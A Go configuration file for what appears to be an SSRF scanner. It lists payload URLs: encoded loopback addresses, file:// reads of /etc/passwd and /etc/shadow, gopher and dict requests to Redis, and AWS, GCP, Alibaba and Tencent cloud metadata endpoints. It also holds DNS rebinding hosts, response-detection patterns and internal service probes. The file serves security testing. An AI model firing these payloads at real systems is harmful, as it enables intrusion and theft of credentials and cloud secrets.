// Package config: ssrf.go SSRF 测试 URL 与 Payload。
package config

// SSRFPayloads SSRF 测试 Payload
var SSRFPayloads = []string{
	"http://127.0.0.1",
	"http://localhost",
	"http://127.0.0.1:80",
	"http://127.0.0.1:22",
	"http://127.0.0.1:3306",
	"http://127.0.0.1:6379",
	"http://[::1]",
	"http://[::]:80",
	"http://0.0.0.0",
	"http://0.0.0.0:80",
	"http://2130706433/",  // 127.0.0.1 十进制
	"http://0x7f000001/",  // 127.0.0.1 十六进制
	"http://017700000001/", // 127.0.0.1 八进制
	"http://127.1/",
	"http://127.0.1/",
	"http://0/",
	"file:///etc/passwd",
	"file:///etc/shadow",
	"file:///c:/windows/win.ini",
	"dict://127.0.0.1:6379/INFO",
	"gopher://127.0.0.1:6379/_INFO",
	"http://metadata.google.internal/computeMetadata/v1/",
	"http://169.254.169.254/latest/meta-data/",  // AWS
	"http://100.100.100.200/latest/meta-data/",  // 阿里云
	"http://metadata.tencentyun.com/latest/meta-data/", // 腾讯云
}

// SSRFDNSRebinding DNS 重绑定测试
var SSRFDNSRebinding = []string{
	"rebind.test.local",
	"rbndr.us/dynamic",
}

// SSRFIndicatorPatterns SSRF 响应指示特征
var SSRFIndicatorPatterns = []string{
	"root:x:0:0:",     // /etc/passwd
	"[boot loader]",   // boot.ini
	"redis_version",   // redis
	"SSH-",            // SSH banner
	"MySQL",           // MySQL
	"ami-id",          // AWS metadata
	"instance-id",     // cloud metadata
	"computeMetadata", // GCP
}

// SSRFInternalServices 内部服务探测列表
var SSRFInternalServices = []struct {
	URL      string
	Expected string
}{
	{"http://127.0.0.1:6379", "redis"},
	{"http://127.0.0.1:11211", "memcached"},
	{"http://127.0.0.1:9200", "elasticsearch"},
	{"http://127.0.0.1:5601", "kibana"},
	{"http://127.0.0.1:2375", "docker"},
	{"http://127.0.0.1:10250", "kubernetes"},
	{"http://127.0.0.1:8080", "jenkins"},
	{"http://127.0.0.1:15672", "rabbitmq"},
	{"http://127.0.0.1:9090", "prometheus"},
}
